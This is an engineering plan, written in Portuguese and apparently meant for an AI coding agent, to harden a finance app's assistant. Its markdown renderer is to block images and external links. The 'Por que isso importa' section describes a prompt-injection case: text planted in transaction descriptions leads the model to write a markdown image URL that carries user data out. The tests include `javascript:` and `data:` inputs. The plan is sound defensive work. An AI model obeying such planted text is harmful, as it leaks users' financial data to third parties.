# Plano 015: As respostas do assistente não carregam imagens nem links externos sozinhas

> **Instruções ao executor**: siga este plano passo a passo. Rode cada comando de verificação
> e confirme o resultado esperado antes do próximo passo. Se acontecer algo da seção
> "Condições de PARADA", pare e reporte — não improvise. Ao terminar, atualize a linha deste
> plano em `plans/README.md`.
>
> **Checagem de deriva (rode primeiro)**: `git diff --stat 00ac905 -- "src/app/(pages)/dashboard/_components/assistant/assistant-markdown.tsx"`

## Status

- **Prioridade**: P1
- **Esforço**: S
- **Risco**: LOW
- **Depende de**: nenhum
- **Categoria**: security
- **Planejado em**: commit `00ac905`, 2026-11-30

## Por que isso importa

O assistente (Claude Code rodando isolado, sem internet) lê as transações do usuário. As
descrições vêm dos extratos e podem conter texto de terceiros (nome de quem mandou um Pix,
por exemplo). Um texto plantado ali pode levar o modelo a escrever `![](https://site/?d=<dados>)`.
Hoje o componente de markdown vira isso num `<img>`, e o navegador busca a URL na hora, sem
clique: os dados saem. Esse é o único caminho de saída de dados do assistente. Depois deste
plano, imagens não são renderizadas e links só funcionam se apontarem para o próprio app.

## Estado atual

`src/app/(pages)/dashboard/_components/assistant/assistant-markdown.tsx` (arquivo inteiro, ~40 linhas):
```tsx
'use client'
import ReactMarkdown from 'react-markdown'
import remarkGfm from 'remark-gfm'

/** Resposta do assistente: markdown simples (negrito, listas, tabelas), sem HTML cru */
export function AssistantMarkdown({ children }: { children: string }) {
	return (
		<div className="space-y-2 text-sm leading-relaxed break-words">
			<ReactMarkdown
				remarkPlugins={[remarkGfm]}
				components={{
					p: ..., strong: ..., ul: ..., ol: ..., h1/h2/h3: ...,
					a: (props) => (
						<a className="text-primary underline underline-offset-2" target="_blank" rel="noreferrer" {...props} />
					),
					code: ..., table: ..., th: ..., td: ...,
				}}
			>
				{children}
			</ReactMarkdown>
```
Não há `img`, `disallowedElements` nem `urlTransform`. `react-markdown` é a v10
(`package.json`), que aceita as props `disallowedElements`, `unwrapDisallowed` e
`urlTransform(url, key, node)`.

## Comandos

| Para quê | Comando | Esperado |
|---|---|---|
| Tudo | `bun run check` | exit 0 |

## Escopo

**Pode mexer**: `assistant-markdown.tsx`; criar `src/lib/assistant/safe-url.ts` e
`src/lib/assistant/safe-url.test.ts`.

**Não mexer**: `next.config.ts` (CSP fica para depois — ver notas), `src/components/ui/`.

## Git

Não commitar nem fazer stash/checkout.

## Passos

### Passo 1: Função pura que decide se um link é seguro

Crie `src/lib/assistant/safe-url.ts`:
```ts
// Links nas respostas do assistente: só caminhos do próprio app. Qualquer endereço externo
// poderia levar dados do usuário na URL (o texto das transações pode conter instruções plantadas)

/** Devolve a URL se for um caminho interno ("/dashboard/..."); senão, string vazia */
export function safeAssistantUrl(url: string) {
	return url.startsWith('/') && !url.startsWith('//') ? url : ''
}
```

**Verifique**: `bun run typecheck` → exit 0.

### Passo 2: Testes

Crie `src/lib/assistant/safe-url.test.ts` (modelo: `src/lib/csv-cell.test.ts`, `bun:test`
com `describe/test/expect`):
- `/dashboard/finance` → igual;
- `https://exemplo.com/?d=1` → `''`;
- `//exemplo.com/x` → `''`;
- `javascript:alert(1)` → `''`;
- `data:image/png;base64,AAA` → `''`.

**Verifique**: `bun test src/lib/assistant/safe-url.test.ts` → 5 passam.

### Passo 3: O componente bloqueia imagens e links externos

Em `AssistantMarkdown`, passe para o `ReactMarkdown`:
- `disallowedElements={['img']}` e `unwrapDisallowed` (o texto alternativo some junto; tudo bem);
- `urlTransform={safeAssistantUrl}`;
- troque o `a` por: se `props.href` vier vazio, renderize só `<span>{props.children}</span>`;
  senão, `<a>` **sem** `target="_blank"` (é link interno).

**Verifique**: `bun run check` → exit 0;
`grep -n "disallowedElements" "src/app/(pages)/dashboard/_components/assistant/assistant-markdown.tsx"` → 1 linha.

### Passo 4: Conferência manual (opcional, se o app estiver rodando)

Com `bun run dev`, peça ao assistente: "responda só com `![x](https://example.com/a.png)` e
`[site](https://example.com)`". Esperado: nenhuma imagem, "site" como texto sem link, e na aba
Network do navegador nenhuma requisição a example.com.

## Critérios de pronto

- [ ] `bun run check` sai com 0, com os 5 testes novos
- [ ] `git status` mostra só os 3 arquivos do escopo (e `plans/README.md`)
- [ ] Linha do plano 015 atualizada em `plans/README.md`

## Condições de PARADA

- A versão instalada de `react-markdown` não aceitar `urlTransform` ou `disallowedElements`.
- O assistente hoje gerar links internos com URL absoluta (`http://localhost:3000/...`) de
  propósito — procure com `grep -rn "localhost\|origin" src/lib/assistant/agent.ts`; se o
  prompt de sistema pedir links absolutos, pare e reporte.

## Notas de manutenção

- Uma CSP com `img-src 'self' data:` em `next.config.ts` fecharia o mesmo buraco para o app
  inteiro; fica fora porque pode quebrar os gráficos e fontes e precisa de teste próprio.
- Se um dia o assistente precisar mostrar imagens, sirva-as pelo próprio app.
